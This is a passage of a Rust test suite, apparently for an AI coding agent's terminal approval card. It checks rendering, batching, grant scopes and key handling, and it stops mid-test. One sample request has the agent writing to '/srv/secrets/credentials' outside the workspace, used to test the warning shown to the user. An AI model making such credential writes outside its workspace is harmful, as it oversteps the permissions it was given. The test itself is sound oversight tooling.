//! The native approval card (`approval_card.rs`) drawn on a `TestBackend`:
//! what each kind of call shows at the reference sizes, what its keys answer,
//! and what wins the keyboard while it is up.
//!
//! These carry the coverage of the Lua menu specs the rewrite deleted
//! (`runtime/ui/tests/approval_menu_ui_spec.lua` and
//! `approval_presentation_ui_spec.lua`): the child context line, the scopes a
//! call offers, the grant words of the always line, and the details view.
//! What those specs covered that moved elsewhere: cramped fail-closed
//! geometry is `approval_card_answers_only_what_is_painted_and_denies_unseen_calls`
//! and `a_tiny_terminal_shows_the_call_without_inviting_blind_approval`, the
//! numbered choices of a plan card are the `runtime_with_plan_card` tests,
//! and the card's options are declared and validated by the option file
//! `runtime/ui/options/approval.json`. The card itself is drawn by the Lua
//! module `runtime/ui/lua/rb/ui/cards/approval.lua`; these tests drive it
//! through the same `call_hook` floor the frame uses, and the fallback card
//! covers a module that fails.

use super::tests::{make_runtime, make_runtime_logging, sent};
use super::*;
use ratatui::backend::TestBackend;
use rb_ipc::{
    ApprovalChoice, ApprovalChoiceOption, ApprovalScope, BatchApprovalItem, GrantBreadth,
};

/// The screen after one frame, one string per row, right blanks trimmed.
fn screen(runtime: &mut TuiRuntime, width: u16, height: u16) -> String {
    let mut terminal = ratatui::Terminal::new(TestBackend::new(width, height)).unwrap();
    terminal
        .draw(|frame| runtime.draw(frame).expect("draw ok"))
        .unwrap();
    let buffer = terminal.backend().buffer().clone();
    (0..buffer.area.height)
        .map(|y| {
            (0..buffer.area.width)
                .map(|x| buffer[(x, y)].symbol().to_string())
                .collect::<String>()
                .trim_end()
                .to_string()
        })
        .collect::<Vec<_>>()
        .join("\n")
}

fn ch(c: char) -> KeyEvent {
    KeyEvent::new(KeyCode::Char(c), KeyModifiers::NONE)
}

fn key(code: KeyCode) -> KeyEvent {
    KeyEvent::new(code, KeyModifiers::NONE)
}

/// A shell card as the daemon sends it, with a pattern grant for the always
/// line (both scopes offered).
pub(super) fn shell_item(id: &str) -> BatchApprovalItem {
    BatchApprovalItem {
        tool_use_id: None,
        grants: Some(rb_schema::approval::ApprovalGrants {
            tool: Some(rb_schema::approval::ApprovalToolGrant::CommandPrefix {
                tool: "shell".to_string(),
                program: "cargo".to_string(),
                args: vec!["nextest".to_string()],
            }),
            directories: vec![],
            standing_scopes: vec![ApprovalScope::Session, ApprovalScope::Project],
        }),
        cwd: Some("/home/u/proj".to_string()),
        approval_id: id.into(),
        tool_name: "shell".into(),
        args: serde_json::json!({ "command": "cargo nextest run -P rb-tui" }),
        reason: "the model wants to run the tests".into(),
        mode: "regular".into(),
        matched_rules: vec!["shell.allow".into()],
        has_preview: false,
        preview: None,
        choices: Vec::new(),
        editable: Some("command".into()),
        served: false,
        auto_review: None,
    }
}

fn asked(items: Vec<BatchApprovalItem>) -> ServerEvent {
    ServerEvent::BatchApprovalRequested {
        session_id: "s-1".into(),
        items,
        held_allow: vec![],
    }
}

/// Send a batch and let the card take keys at once (the quiet gap is for a
/// card that came up while the user typed, not for these tests).
pub(super) async fn ask(runtime: &mut TuiRuntime, items: Vec<BatchApprovalItem>) {
    runtime
        .handle_server_event(asked(items))
        .await
        .expect("approval event");
    runtime.surface.approval_quiet = Default::default();
}

/// The one approval decision the client sent, if any.
fn one_decision(requests: &[ClientRequest]) -> Option<rb_ipc::ApprovalDecision> {
    requests.iter().find_map(|request| match request {
        ClientRequest::BatchApprovalResponse { decisions, .. } => {
            decisions.values().next().cloned()
        }
        _ => None,
    })
}

/// The decision of the last response the client sent: a test that answers
/// one card after another reads the newest, not the first.
fn last_decision(requests: &[ClientRequest]) -> Option<rb_ipc::ApprovalDecision> {
    requests.iter().rev().find_map(|request| match request {
        ClientRequest::BatchApprovalResponse { decisions, .. } => {
            decisions.values().next().cloned()
        }
        _ => None,
    })
}

/// Every decision of the (single) response the client sent.
fn all_decisions(
    requests: &[ClientRequest],
) -> std::collections::HashMap<String, rb_ipc::ApprovalDecision> {
    requests
        .iter()
        .find_map(|request| match request {
            ClientRequest::BatchApprovalResponse { decisions, .. } => Some(decisions.clone()),
            _ => None,
        })
        .unwrap_or_default()
}

// --- render: the five shapes at the two reference sizes --------------------------

#[tokio::test]
async fn a_shell_card_shows_the_call_at_both_reference_sizes() {
    for (width, height) in [(80, 24), (40, 12)] {
        let (_dir, mut runtime, _rx) = make_runtime().await;
        runtime.surface.mode = "approval".into();
        runtime
            .snapshot
            .approval
            .batch
            .push(crate::state::ApprovalRequestView {
                approval_id: "sh-1".into(),
                session_id: "s-1".into(),
                tool_name: "shell".into(),
                args: serde_json::json!({ "command": "cargo nextest run -P rb-tui" }),
                cwd: Some("/home/u/proj".into()),
                reason: Some("the model wants to run the tests".into()),
                mode: Some("regular".into()),
                grants: shell_item("sh-1").grants,
                editable: Some("command".into()),
                ..Default::default()
            });
        let shown = screen(&mut runtime, width, height);
        assert!(shown.contains("run shell"), "{width}x{height}:\n{shown}");
        assert!(
            shown.contains("cargo nextest run -P rb-tui"),
            "{width}x{height}:\n{shown}"
        );
        assert!(shown.contains("/home/u/proj"), "{width}x{height}:\n{shown}");
        assert!(
            shown.contains("the model wants to run the tests"),
            "{width}x{height}:\n{shown}"
        );
        // The always line and the one-key choices: what an answer means.
        // (The 40-column card wraps the words; the meaning stays.)
        if width >= 80 {
            assert!(
                shown.contains("a  always allow “cargo nextest run -P rb-tui” in this project"),
                "{width}x{height}:\n{shown}"
            );
        } else {
            assert!(
                shown.contains("a  always allow"),
                "{width}x{height}:\n{shown}"
            );
        }
        // How much of the footer fits depends on the width; both sizes at
        // least name the answer and the denial.
        assert!(
            shown.contains("y approve · a always · tab scope · n"),
            "{width}x{height}:\n{shown}"
        );
        if width >= 80 {
            assert!(
                shown.contains("t tell why · e edit · d all"),
                "{width}x{height}:\n{shown}"
            );
        }
        assert_eq!(
            runtime.surface.approval_reviewable.as_deref(),
            Some("sh-1"),
            "{width}x{height} must show a reviewable card"
        );
    }
}

#[tokio::test]
async fn an_edit_card_shows_the_first_diff_hunk_at_both_reference_sizes() {
    // A three-line hunk, small enough for the always line at 80x24.
    let preview = "@@edit_file@@\nsrc/main.rs +2 -1\n@ -10,2 +10,3\n \
                   10\tkept\n-11\told line\n+11\tnew line\n";
    for (width, height) in [(80, 24), (40, 12)] {
        let (_dir, mut runtime, _rx) = make_runtime().await;
        runtime.surface.mode = "approval".into();
        runtime
            .snapshot
            .approval
            .batch
            .push(crate::state::ApprovalRequestView {
                approval_id: "ed-1".into(),
                session_id: "s-1".into(),
                tool_name: "edit_file".into(),
                args: serde_json::json!({ "path": "src/main.rs" }),
                cwd: Some("/home/u/proj".into()),
                has_preview: true,
                preview: Some(rb_schema::approval::ApprovalPreview {
                    tool_use_id: "ed-1".into(),
                    args: serde_json::json!({ "path": "src/main.rs" }),
                    text: preview.to_string(),
                    revision: None,
                }),
                ..Default::default()
            });
        let shown = screen(&mut runtime, width, height);
        // The title carries the counts the preview's header reported.
        assert!(
            shown.contains("edit src/main.rs +2 -1"),
            "{width}x{height}:\n{shown}"
        );
        assert!(
            shown.contains("@ -10,2 +10,3"),
            "{width}x{height}:\n{shown}"
        );
        // The preview draws through the shipped diff renderer: its sign
        // gutter and number column, the same layout the transcript shows.
        assert!(
            shown.contains("- 11 old line"),
            "{width}x{height}:\n{shown}"
        );
        assert!(
            shown.contains("+ 11 new line"),
            "{width}x{height}:\n{shown}"
        );
        // An edit's `d` names the diff (the wide card fits the word), and
        // the card never claims a diff it does not have.
        if width >= 80 {
            assert!(shown.contains("d diff"), "{width}x{height}:\n{shown}");
        }
        assert!(
            !shown.contains("no diff available"),
            "{width}x{height}:\n{shown}"
        );
        assert_eq!(
            runtime.surface.approval_reviewable.as_deref(),
            Some("ed-1"),
            "{width}x{height} must show a reviewable card"
        );
    }
}

#[tokio::test]
async fn a_request_outside_the_workspace_says_so_in_the_where_row() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "approval".into();
    runtime
        .snapshot
        .workspace_roots
        .push(crate::state::WorkspaceRootView {
            path: "/home/u/proj".into(),
            writable: true,
            origin: "cwd".into(),
        });
    let card = |cwd: &str| crate::state::ApprovalRequestView {
        approval_id: "out-1".into(),
        session_id: "s-1".into(),
        tool_name: "path_scope".into(),
        args: serde_json::json!({
            "path": "/srv/secrets/credentials",
            "access": "write",
            "via": "write_file",
        }),
        cwd: Some(cwd.to_string()),
        ..Default::default()
    };
    runtime.snapshot.approval.batch.push(card("/srv/secrets"));
    let outside = screen(&mut runtime, 80, 24);
    assert!(
        outside.contains("/srv/secrets  ·  outside workspace"),
        "{outside}"
    );
    // Inside a root: the same row, no warning.
    runtime.snapshot.approval.batch[0] = card("/home/u/proj");
    let inside = screen(&mut runtime, 80, 24);
    assert!(inside.contains("/home/u/proj"), "{inside}");
    assert!(
        !inside.contains("outside workspace"),
        "a cwd inside a root is not outside: {inside}"
    );
    // The cramped 40x12 card keeps the warning.
    runtime.snapshot.approval.batch[0] = card("/srv/secrets");
    let cramped = screen(&mut runtime, 40, 12);
    assert!(cramped.contains("outside workspace"), "{cramped}");
}

#[tokio::test]
async fn a_child_agents_request_names_the_child_and_strips_the_reason() {
    for (width, height) in [(80, 24), (40, 12)] {
        let (_dir, mut runtime, _rx) = make_runtime().await;
        runtime.surface.mode = "approval".into();
        runtime.snapshot.runs.by_id.insert(
            "child-7".into(),
            serde_json::json!({
                "alias": "inspect", "focus": "Inspect parser", "status": "running"
            }),
        );
        runtime
            .snapshot
            .approval
            .batch
            .push(crate::state::ApprovalRequestView {
                approval_id: "ch-1".into(),
                session_id: "s-1".into(),
                tool_name: "shell".into(),
                args: serde_json::json!({ "command": "grep -rn TODO src" }),
                cwd: Some("/home/u/proj".into()),
                reason: Some(
                    "Agent inspect (child-7) asks to run a shell call. More context.".into(),
                ),
                ..Default::default()
            });
        let shown = screen(&mut runtime, width, height);
        // The title carries the child as the user reads it (the alias, not
        // the id), and the why sentence drops the requester prefix.
        assert!(
            shown.contains("child: inspect"),
            "{width}x{height}:\n{shown}"
        );
        assert!(
            shown.contains("asks to run a shell call"),
            "{width}x{height}:\n{shown}"
        );
        assert!(
            !shown.contains("child-7"),
            "the session id is a `?` detail, not folded content:\n{shown}"
        );
        assert!(
            !shown.contains("Agent inspect"),
            "{width}x{height}:\n{shown}"
        );
    }
    // A child the client has not heard of is named by its id.
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "approval".into();
    runtime
        .snapshot
        .approval
        .batch
        .push(crate::state::ApprovalRequestView {
            approval_id: "ch-2".into(),
            session_id: "s-1".into(),
            tool_name: "shell".into(),
            args: serde_json::json!({ "command": "grep -rn TODO src" }),
            cwd: Some("/home/u/proj".into()),
            reason: Some("Agent gone (child-9) asks to run a shell call".into()),
            ..Default::default()
        });
    let shown = screen(&mut runtime, 80, 24);
    assert!(shown.contains("child: child-9"), "{shown}");
}

#[tokio::test]
async fn a_batch_shows_its_place_and_answers_atomically() {
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    ask(
        &mut runtime,
        vec![shell_item("b-1"), shell_item("b-2"), shell_item("b-3")],
    )
    .await;
    assert!(screen(&mut runtime, 80, 24).contains("1 of 3"));
    assert!(screen(&mut runtime, 40, 12).contains("1 of 3"));
    // The batch is one answer: nothing goes out until every card is decided,
    // and the count follows what is left (the last card stands alone). Each
    // card that comes up waits for the keyboard to rest (the quiet gap), so
    // the test lifts it as the user's pause would.
    runtime.handle_key(ch('n')).await.unwrap();
    runtime.surface.approval_quiet = Default::default();
    assert!(
        one_decision(&sent(&log).await).is_none(),
        "nothing sent while two cards wait"
    );
    let shown = screen(&mut runtime, 80, 24);
    assert!(shown.contains("1 of 2"), "after denying b-1: {shown}");
    assert_eq!(
        runtime.surface.approval_reviewable.as_deref(),
        Some("b-2"),
        "the next card is what is painted"
    );
    runtime.handle_key(ch('n')).await.unwrap();
    runtime.surface.approval_quiet = Default::default();
    assert!(
        one_decision(&sent(&log).await).is_none(),
        "nothing sent while one card waits"
    );
    let shown = screen(&mut runtime, 80, 24);
    assert!(
        !shown.contains("1 of "),
        "the last card carries no count: {shown}"
    );
    assert_eq!(
        runtime.surface.approval_reviewable.as_deref(),
        Some("b-3"),
        "the last card is what is painted"
    );
    runtime.handle_key(ch('n')).await.unwrap();
    let decisions = all_decisions(&sent(&log).await);
    assert_eq!(decisions.len(), 3, "one response for the whole batch");
    for id in ["b-1", "b-2", "b-3"] {
        assert!(!decisions[id].approved, "{id}");
    }
    assert_eq!(runtime.surface.mode, "normal");
}

// --- keys ------------------------------------------------------------------------

#[tokio::test]
async fn y_allows_the_call_once() {
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    ask(&mut runtime, vec![shell_item("y-1")]).await;
    screen(&mut runtime, 80, 24);
    runtime.handle_key(ch('y')).await.unwrap();
    let decision = one_decision(&sent(&log).await).expect("a response");
    assert!(decision.approved);
    assert_eq!(decision.scope, ApprovalScope::Once);
    assert_eq!(decision.grant, None, "once makes no standing grant");
    assert!(runtime.snapshot.approval.batch.is_empty());
    assert_eq!(
        runtime.surface.mode, "normal",
        "the mode before the card returns"
    );
}

#[tokio::test]
async fn a_sends_the_grant_at_the_breadth_and_scope_tab_left_it_on() {
    // A pattern grant offers exact, prefix and program, in both scopes.
    for (tabs, scope, breadth, words) in [
        (
            0,
            ApprovalScope::Project,
            GrantBreadth::Exact,
            "“cargo nextest run -P rb-tui” in this project",
        ),
        (
            1,
            ApprovalScope::Project,
            GrantBreadth::Prefix,
            "“cargo nextest …” in this project",
        ),
        (
            2,
            ApprovalScope::Project,
            GrantBreadth::Program,
            "“cargo …” in this project",
        ),
        (
            3,
            ApprovalScope::Session,
            GrantBreadth::Exact,
            "“cargo nextest run -P rb-tui” in this session",
        ),
        (
            4,
            ApprovalScope::Session,
            GrantBreadth::Prefix,
            "“cargo nextest …” in this session",
        ),
        (
            5,
            ApprovalScope::Session,
            GrantBreadth::Program,
            "“cargo …” in this session",
        ),
    ] {
        let (_dir, mut runtime, log) = make_runtime_logging().await;
        runtime.surface.mode = "normal".into();
        ask(&mut runtime, vec![shell_item("a-1")]).await;
        screen(&mut runtime, 80, 24);
        for _ in 0..tabs {
            runtime.handle_key(key(KeyCode::Tab)).await.unwrap();
        }
        // The always line says what `a` would allow, at the current stop.
        let shown = screen(&mut runtime, 80, 24);
        assert!(
            shown.contains(&format!("a  always allow {words}")),
            "{tabs} tabs:\n{shown}"
        );
        runtime.handle_key(ch('a')).await.unwrap();
        let decision = one_decision(&sent(&log).await).expect("a response");
        assert!(decision.approved, "{tabs} tabs");
        assert_eq!(decision.scope, scope, "{tabs} tabs");
        assert_eq!(decision.grant, Some(breadth), "{tabs} tabs");
    }
}

#[tokio::test]
async fn an_exact_grant_has_no_breadth_to_choose_and_tab_cycles_the_scope() {
    for (tabs, scope) in [(0, ApprovalScope::Project), (1, ApprovalScope::Session)] {
        let (_dir, mut runtime, log) = make_runtime_logging().await;
        runtime.surface.mode = "normal".into();
        let mut item = shell_item("a-2");
        item.args = serde_json::json!({ "command": "rm -r build" });
        item.grants = Some(rb_schema::approval::ApprovalGrants {
            tool: Some(rb_schema::approval::ApprovalToolGrant::ExactCommand {
                tool: "shell".into(),
                command: "rm -r build".into(),
            }),
            directories: vec![],
            standing_scopes: vec![ApprovalScope::Session, ApprovalScope::Project],
        });
        ask(&mut runtime, vec![item]).await;
        screen(&mut runtime, 80, 24);
        for _ in 0..tabs {
            runtime.handle_key(key(KeyCode::Tab)).await.unwrap();
        }
        runtime.handle_key(ch('a')).await.unwrap();
        let decision = one_decision(&sent(&log).await).expect("a response");
        assert!(decision.approved, "{tabs} tabs");
        assert_eq!(decision.scope, scope, "{tabs} tabs");
        assert_eq!(
            decision.grant,
            Some(GrantBreadth::Exact),
            "an exact grant has no wider breadth"
        );
    }
}

#[tokio::test]
async fn a_card_offers_only_the_scopes_the_call_lists() {
    // A call a rule of the config asked about offers no standing answer.
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    let mut once_only = shell_item("s-0");
    once_only.grants = Some(rb_schema::approval::ApprovalGrants {
        tool: None,
        directories: vec![],
        standing_scopes: vec![],
    });
    ask(&mut runtime, vec![once_only]).await;
    let shown = screen(&mut runtime, 80, 24);
    assert!(!shown.contains("always allow"), "{shown}");
    runtime.handle_key(ch('a')).await.unwrap();
    assert!(
        one_decision(&sent(&log).await).is_none(),
        "`a` is not offered"
    );
    runtime.handle_key(key(KeyCode::Tab)).await.unwrap();
    assert!(
        one_decision(&sent(&log).await).is_none(),
        "`tab` changes nothing"
    );
    runtime.handle_key(ch('y')).await.unwrap();
    assert_eq!(
        one_decision(&sent(&log).await).expect("y answers").scope,
        ApprovalScope::Once
    );

    // Only session offered: the always line waits for `tab` to reach it.
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    let mut session_only = shell_item("s-1");
    session_only.grants = Some(rb_schema::approval::ApprovalGrants {
        tool: Some(rb_schema::approval::ApprovalToolGrant::ExactCommand {
            tool: "shell".into(),
            command: "cargo build".into(),
        }),
        directories: vec![],
        standing_scopes: vec![ApprovalScope::Session],
    });
    session_only.args = serde_json::json!({ "command": "cargo build" });
    ask(&mut runtime, vec![session_only]).await;
    assert!(
        !screen(&mut runtime, 80, 24).contains("always allow"),
        "project is not offered, and the choice starts there"
    );
    runtime.handle_key(ch('a')).await.unwrap();
    assert!(
        one_decision(&sent(&log).await).is_none(),
        "`a` at an unoffered scope answers nothing"
    );
    runtime.handle_key(key(KeyCode::Tab)).await.unwrap();
    let shown = screen(&mut runtime, 80, 24);
    assert!(
        shown.contains("a  always allow “cargo build” in this session"),
        "{shown}"
    );
    assert!(
        !shown.contains("in this project"),
        "the card never offers the project: {shown}"
    );
    runtime.handle_key(ch('a')).await.unwrap();
    let decision = one_decision(&sent(&log).await).expect("a response");
    assert_eq!(decision.scope, ApprovalScope::Session);
}

#[tokio::test]
async fn the_always_line_names_what_each_kind_of_grant_allows() {
    let cases: Vec<(Option<rb_schema::approval::ApprovalToolGrant>, &str)> = vec![
        (
            Some(rb_schema::approval::ApprovalToolGrant::ExactCommand {
                tool: "shell".into(),
                command: "echo REVIEW".into(),
            }),
            "always allow “echo REVIEW”",
        ),
        (
            Some(rb_schema::approval::ApprovalToolGrant::CommandPrefix {
                tool: "shell".into(),
                program: "cargo".into(),
                args: vec!["nextest".into()],
            }),
            "always allow “cargo nextest …”",
        ),
        (
            Some(rb_schema::approval::ApprovalToolGrant::WholeTool {
                tool: "read_file".into(),
            }),
            "always allow read_file",
        ),
        (
            Some(rb_schema::approval::ApprovalToolGrant::Host {
                tool: "web_fetch".into(),
                host: "example.test".into(),
            }),
            "always allow example.test",
        ),
        (
            Some(rb_schema::approval::ApprovalToolGrant::WriteDirectory {
                tool: "write_file".into(),
                directory: "/home/u/proj/out".into(),
            }),
            "always allow writes under /home/u/proj/out",
        ),
        // An older daemon that sent no grants: the tool itself is the words.
        (None, "always allow shell"),
    ];
    for (grant, words) in cases {
        let (_dir, mut runtime, _rx) = make_runtime().await;
        runtime.surface.mode = "approval".into();
        runtime
            .snapshot
            .approval
            .batch
            .push(crate::state::ApprovalRequestView {
                approval_id: "g-1".into(),
                session_id: "s-1".into(),
                tool_name: "shell".into(),
                args: serde_json::json!({ "command": "cargo nextest run" }),
                grants: Some(rb_schema::approval::ApprovalGrants {
                    tool: grant,
                    directories: vec![],
                    standing_scopes: vec![ApprovalScope::Session, ApprovalScope::Project],
                }),
                ..Default::default()
            });
        // Prefix is the middle stop of `tab`; start the choice there.
        runtime.surface.approval_grant = crate::state::ApprovalGrantChoice {
            breadth: GrantBreadth::Prefix,
            scope: ApprovalScope::Project,
        };
        let shown = screen(&mut runtime, 80, 24);
        assert!(
            shown.contains(&format!("a  {words} in this project")),
            "{shown}"
        );
    }
}

#[tokio::test]
async fn n_denies_the_call() {
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    ask(&mut runtime, vec![shell_item("n-1")]).await;
    screen(&mut runtime, 80, 24);
    runtime.handle_key(ch('n')).await.unwrap();
    let decision = one_decision(&sent(&log).await).expect("a response");
    assert!(!decision.approved);
    assert_eq!(decision.scope, ApprovalScope::Once);
    assert!(runtime.snapshot.approval.batch.is_empty());
}

#[tokio::test]
async fn t_denies_with_the_reason_the_model_reads() {
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    ask(&mut runtime, vec![shell_item("t-1")]).await;
    screen(&mut runtime, 80, 24);
    runtime.handle_key(ch('t')).await.unwrap();
    let typing = screen(&mut runtime, 80, 24);
    assert!(
        typing.contains("> tell the model why ▏"),
        "the words being typed show on the card:\n{typing}"
    );
    for c in "use the staging database instead".chars() {
        runtime.handle_key(ch(c)).await.unwrap();
    }
    let typed = screen(&mut runtime, 80, 24);
    assert!(
        typed.contains("use the staging database instead"),
        "{typed}"
    );
    runtime.handle_key(key(KeyCode::Enter)).await.unwrap();
    let decision = one_decision(&sent(&log).await).expect("a response");
    assert!(!decision.approved);
    assert_eq!(
        decision.reason.as_deref(),
        Some("use the staging database instead")
    );
    assert!(decision.continue_turn, "the agent goes on with the words");
    assert_eq!(runtime.surface.approval_feedback, None, "the editor closed");
}

#[tokio::test]
async fn e_opens_the_editable_argument_of_the_card() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "approval".into();
    runtime
        .snapshot
        .approval
        .batch
        .push(crate::state::ApprovalRequestView {
            approval_id: "e-1".into(),
            session_id: "s-1".into(),
            tool_name: "shell".into(),
            args: serde_json::json!({ "command": "cargo build" }),
            editable: Some("command".into()),
            ..Default::default()
        });
    screen(&mut runtime, 80, 24);
    runtime.handle_key(ch('e')).await.unwrap();
    assert_eq!(
        runtime.pending_editor,
        Some(editor::EditorJob::ApprovalInput),
        "`e` opens the argument the card named"
    );
    // A card with nothing editable says so and opens nothing.
    runtime.snapshot.approval.batch[0].editable = None;
    runtime.pending_editor = None;
    runtime.handle_key(ch('e')).await.unwrap();
    assert_eq!(runtime.pending_editor, None);
    assert_eq!(
        runtime.snapshot.daemon.status,
        "nothing on this card can be edited"
    );
}

#[tokio::test]
async fn d_unfolds_the_whole_body_and_folds_it_again() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "approval".into();
    let long = (1..=9)
        .map(|n| format!("echo LINE-{n}"))
        .collect::<Vec<_>>()
        .join("\n");
    runtime
        .snapshot
        .approval
        .batch
        .push(crate::state::ApprovalRequestView {
            approval_id: "d-1".into(),
            session_id: "s-1".into(),
            tool_name: "shell".into(),
            args: serde_json::json!({ "command": long }),
            cwd: Some("/home/u/proj".into()),
            ..Default::default()
        });
    let folded = screen(&mut runtime, 80, 24);
    assert!(folded.contains("echo LINE-6"), "{folded}");
    assert!(folded.contains("… 3 more rows (d shows all)"), "{folded}");
    assert!(!folded.contains("echo LINE-9"), "{folded}");
    runtime.handle_key(ch('d')).await.unwrap();
    let shown = screen(&mut runtime, 80, 24);
    assert!(shown.contains("echo LINE-9"), "{shown}");
    assert!(
        !shown.contains("more rows"),
        "the unfolded body has no cap line: {shown}"
    );
    runtime.handle_key(ch('d')).await.unwrap();
    let refolded = screen(&mut runtime, 80, 24);
    assert!(
        refolded.contains("… 3 more rows (d shows all)"),
        "{refolded}"
    );
}

#[tokio::test]
async fn question_mark_shows_the_rows_a_reviewer_wants() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "approval".into();
    runtime
        .snapshot
        .approval
        .batch
        .push(crate::state::ApprovalRequestView {
            approval_id: "q-1".into(),
            session_id: "s-1".into(),
            tool_name: "shell".into(),
            args: serde_json::json!({ "command": "cargo build" }),
            cwd: Some("/home/u/proj".into()),
            reason: Some("the model wants to build".into()),
            mode: Some("regular".into()),
            matched_rules: vec!["shell.allow".into(), "plan.ask".into()],
            ..Default::default()
        });
    let folded = screen(&mut runtime, 80, 40);
    assert!(folded.contains("cargo build"), "{folded}");
    assert!(
        !folded.contains("q-1"),
        "the call id is a detail, not folded content:\n{folded}"
    );
    assert!(
        !folded.contains("shell.allow"),
        "rule ids are details:\n{folded}"
    );
    runtime.handle_key(ch('?')).await.unwrap();
    let details = screen(&mut runtime, 80, 40);
    for row in [
        "call: q-1",
        "session: s-1",
        "mode: regular",
        "matched: shell.allow, plan.ask",
        "cwd: /home/u/proj",
    ] {
        assert!(details.contains(row), "missing `{row}`:\n{details}");
    }
    runtime.handle_key(ch('?')).await.unwrap();
    let hidden = screen(&mut runtime, 80, 40);
    assert!(!hidden.contains("q-1"), "{hidden}");
}

#[tokio::test]
async fn escape_answers_nothing_and_returns_from_the_words_being_typed() {
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    ask(&mut runtime, vec![shell_item("esc-1")]).await;
    screen(&mut runtime, 80, 24);
    // Esc on the card itself: the card waits, nothing is sent.
    runtime.handle_key(key(KeyCode::Esc)).await.unwrap();
    assert!(
        one_decision(&sent(&log).await).is_none(),
        "Esc does not answer the card"
    );
    assert_eq!(runtime.snapshot.approval.batch.len(), 1);
    assert_eq!(runtime.surface.mode, "approval");
    // Esc while typing a denial reason: back to the card, words discarded.
    runtime.handle_key(ch('t')).await.unwrap();
    for c in "not this".chars() {
        runtime.handle_key(ch(c)).await.unwrap();
    }
    runtime.handle_key(key(KeyCode::Esc)).await.unwrap();
    assert_eq!(runtime.surface.approval_feedback, None);
    assert!(
        !screen(&mut runtime, 80, 24).contains("tell the model why"),
        "the typing line is gone"
    );
    assert!(
        one_decision(&sent(&log).await).is_none(),
        "nothing was sent"
    );
    // The card still answers after the escape.
    runtime.handle_key(ch('n')).await.unwrap();
    assert!(!one_decision(&sent(&log).await).expect("n denies").approved);
}

/// The terminal cursor one frame places, and the cell it sits on; `None`
/// when the frame places none, which hides it.
pub(super) fn frame_cursor(
    runtime: &mut TuiRuntime,
    width: u16,
    height: u16,
) -> Option<(u16, u16, String)> {
    let mut terminal = ratatui::Terminal::new(TestBackend::new(width, height)).unwrap();
    let ((), observation) = super::inspection::observe(|| {
        terminal
            .draw(|frame| runtime.draw(frame).expect("draw ok"))
            .map(|_| ())
            .unwrap()
    });
    let cursor = observation.cursor?;
    let cell = terminal.backend().buffer()[(cursor.x, cursor.y)]
        .symbol()
        .to_string();
    Some((cursor.x, cursor.y, cell))
}

/// Regression: the card left the input's cursor where the input had been,
/// a bar blinking inside the card. The card places none until words are
/// typed on it, and then the cursor sits on their caret.
#[tokio::test]
async fn the_card_shows_a_cursor_only_on_the_words_being_typed() {
    let (_dir, mut runtime, _log) = make_runtime_logging().await;
    runtime.surface.mode = "insert".into();
    assert!(
        frame_cursor(&mut runtime, 80, 24).is_some(),
        "the input shows its cursor before the card"
    );
    ask(&mut runtime, vec![shell_item("cur-1")]).await;
    assert_eq!(
        frame_cursor(&mut runtime, 80, 24),
        None,
        "no field on the card is typed in: no cursor"
    );

    runtime.handle_key(ch('t')).await.unwrap();
    let (x, y, cell) = frame_cursor(&mut runtime, 80, 24).expect("a cursor on the reason");
    assert_eq!(cell, "▏", "the cursor sits on the caret");
    let row = screen(&mut runtime, 80, 24)
        .lines()
        .nth(usize::from(y))
        .unwrap()
        .to_string();
    assert!(row.contains("> tell the model why ▏"), "{row}");

    for c in "no".chars() {
        runtime.handle_key(ch(c)).await.unwrap();
    }
    assert_eq!(
        frame_cursor(&mut runtime, 80, 24),
        Some((x + 2, y, "▏".to_string())),
        "the cursor follows the words"
    );

    runtime.handle_key(key(KeyCode::Esc)).await.unwrap();
    assert_eq!(
        frame_cursor(&mut runtime, 80, 24),
        None,
        "back on the card: no cursor"
    );

    runtime.handle_key(ch('n')).await.unwrap();
    assert!(
        frame_cursor(&mut runtime, 80, 24).is_some(),
        "the card answered: the input has its cursor back"
    );
}

/// Regression: a question that arrived while the words of `t` were typed
/// took the keys, but the cursor stayed on the hidden reason. The frame's
/// end gives the cursor to whoever holds the keys.
#[tokio::test]
async fn a_question_over_the_words_being_typed_takes_the_cursor_away() {
    let (_dir, mut runtime, _log) = make_runtime_logging().await;
    runtime.surface.mode = "insert".into();
    ask(&mut runtime, vec![shell_item("q-over-1")]).await;
    runtime.handle_key(ch('t')).await.unwrap();
    runtime.handle_key(ch('n')).await.unwrap();
    assert!(
        frame_cursor(&mut runtime, 80, 24).is_some(),
        "the cursor is on the reason"
    );
    let trust = rb_schema::question::Question {
        id: "q-1".to_string(),
        session_id: Some("s-1".to_string()),
        kind: rb_schema::question::QuestionKind::Trust,
        title: "Trust the workspace /work/shop?".to_string(),
        body: String::new(),
        options: vec![
            rb_schema::question::QuestionOption::new("trust", "Trust and load it"),
            rb_schema::question::QuestionOption::new("skip", "Not now"),
        ],
        default: "skip".to_string(),
        source: None,
        fields: Vec::new(),
        url: None,
        items: Vec::new(),
    };
    runtime
        .handle_server_event(ServerEvent::Question { question: trust })
        .await
        .unwrap();
    runtime.sync_question_card();
    assert!(
        runtime.surface.approval_feedback.is_some(),
        "the words wait"
    );
    assert_eq!(
        frame_cursor(&mut runtime, 80, 24),
        None,
        "the question holds the keys and has no field"
    );
}

/// Regression: on a card taller than its room the words of `t`, its last
/// row, were scrolled out of view and had no cursor. The card scrolls to
/// the caret.
#[tokio::test]
async fn a_tall_card_scrolls_to_the_words_being_typed() {
    let (_dir, mut runtime, _log) = make_runtime_logging().await;
    runtime.surface.mode = "insert".into();
    let mut item = shell_item("tall-1");
    let command: Vec<String> = (1..=30).map(|n| format!("echo line {n}")).collect();
    item.args = serde_json::json!({ "command": command.join("\n") });
    ask(&mut runtime, vec![item]).await;
